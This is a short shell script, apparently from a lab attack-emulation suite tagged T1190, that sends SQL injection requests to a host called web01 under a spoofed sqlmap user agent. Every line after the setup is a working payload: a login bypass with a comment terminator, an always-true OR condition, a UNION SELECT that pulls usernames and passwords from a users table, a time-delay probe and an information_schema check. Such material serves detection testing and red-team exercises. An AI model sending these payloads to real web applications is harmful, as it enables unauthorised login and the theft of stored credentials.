#!/bin/sh
# SQL injection against web01's login and product pages: auth bypass and a UNION data dump (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
AGENT="sqlmap/1.8.2#stable (https://sqlmap.org)"
step "Injecting SQL into web01"
hit "/login.php?user=admin%27--+-&pass=x"
hit "/products.php?id=1%27%20OR%20%271%27=%271"
hit "/products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users--"
hit "/search.php?q=%27%3BWAITFOR%20DELAY%20%270:0:5%27--"
hit "/products.php?id=1%20AND%20(SELECT%201%20FROM%20information_schema.tables)"
say "SQL injection payloads sent"
done_attack "sqli finished"
